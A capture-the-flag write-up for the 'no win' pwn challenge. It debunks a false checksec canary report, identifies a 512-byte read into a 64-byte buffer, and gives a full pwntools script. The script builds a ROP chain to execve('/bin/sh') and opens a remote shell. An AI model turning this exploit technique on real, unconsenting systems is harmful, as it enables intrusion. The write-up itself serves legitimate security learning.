---
title: no win
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Statically linked binary with an unchecked read and no win function. checksec reports a canary, but that is a false positive from static libc symbols; main returns through a bare leave; ret, so the intended path is ROP to execve("/bin/sh").
summary: N0v4CTF 2026 · static ROP to execve, no win function to call
solver: w6rst
points: 500
files:
  - no-win
  - chall.c
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The binary is `EXEC` (no PIE), statically linked, NX enabled, partial RELRO. The source is included:

```c
int main(void) {
    char buf[64];
    setvbuf(stdout, NULL, _IONBF, 0);
    puts("no win(), so good luck");
    printf("> ");
    read(STDIN_FILENO, buf, 512);
    return 0;
}
```

The disassembly of the epilogue is the key:

```asm
401952  lea rax, [rbp-0x40]
401956  mov edx, 0x200
40195e  mov edi, 0
401963  call __libc_read
401968  mov eax, 0
40196d  leave
40196e  ret
```

There is **no** `mov rax, fs:0x28` / `xor` / `__stack_chk_fail` sequence. `checksec` reports "Canary: True" only because the statically linked libc contains those symbols and strings; the detection is a heuristic, and the disassembly disproves it. That is why this seems hard at first and turns out to be a plain overflow.

Because it is static, the binary carries a huge amount of code, but a gadget scan showed the usual `pop rdi; ret` is absent.

## Vulnerability

`read(0, rbp-0x40, 0x200)` writes 512 bytes into a 64-byte buffer with no canary, so the saved return address at `rbp+8` is reachable at offset `0x48`.

There is no `win()`, no `system` import, and no libc to leak — the challenge is explicitly "make your own way out", i.e. build a syscall-oriented ROP chain from what the binary contains.

## Exploitation

Available gadgets were recovered by scanning executable segments with capstone (ROPgadget was not installed, and pwntools' `ROP()` missed them):

```asm
pop rdi; pop rbp; ret          0x402128
pop rsi; pop r15; pop rbp; ret 0x402126
pop rdx; ret                   0x413210
pop rax; ret                   0x427eeb
syscall; ret                   0x410f46
read                           0x41feb0
```

Chain:

1. `read(0, .bss, 8)` — load the string `/bin/sh` into writable memory. The extra pops after `rdi`/`rsi` are simply filler.
2. `execve(.bss, NULL, NULL)` — `rax = 59`, `rdi` = pointer to `/bin/sh`, `rsi = rdx = 0`, then `syscall`.

After the chain returns into the shell, the second `send` provides the `/bin/sh` bytes (the stage-1 `read` consumes exactly 8 of them). A short sleep between sends keeps stage 2 from being swallowed by the first `read`.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './x/no-win/no-win'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'   # 'debug' for packet tracing

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# static binary, no canary despite checksec: main ends in leave; ret
offset = 0x48

POP_RDI_RBP = 0x402128
POP_RSI_R15_RBP = 0x402126
POP_RDX = 0x413210
POP_RAX = 0x427eeb
SYSCALL = 0x410f46
READ = 0x41feb0
BSS = elf.get_section_by_name('.bss').header.sh_addr + 0x400

chain = flat(
    POP_RDI_RBP, 0, 0,
    POP_RSI_R15_RBP, BSS, 0, 0,
    POP_RDX, 8,
    READ,
    POP_RDI_RBP, BSS, 0,
    POP_RSI_R15_RBP, 0, 0, 0,
    POP_RDX, 0,
    POP_RAX, 59,
    SYSCALL,
)

io = start()

sa(b'> ', flat(b'A' * offset, chain))
sleep(0.2)
sl(b'/bin/sh\x00')
sleep(0.3)
sl(b'cat flag.txt')

io.interactive()
```
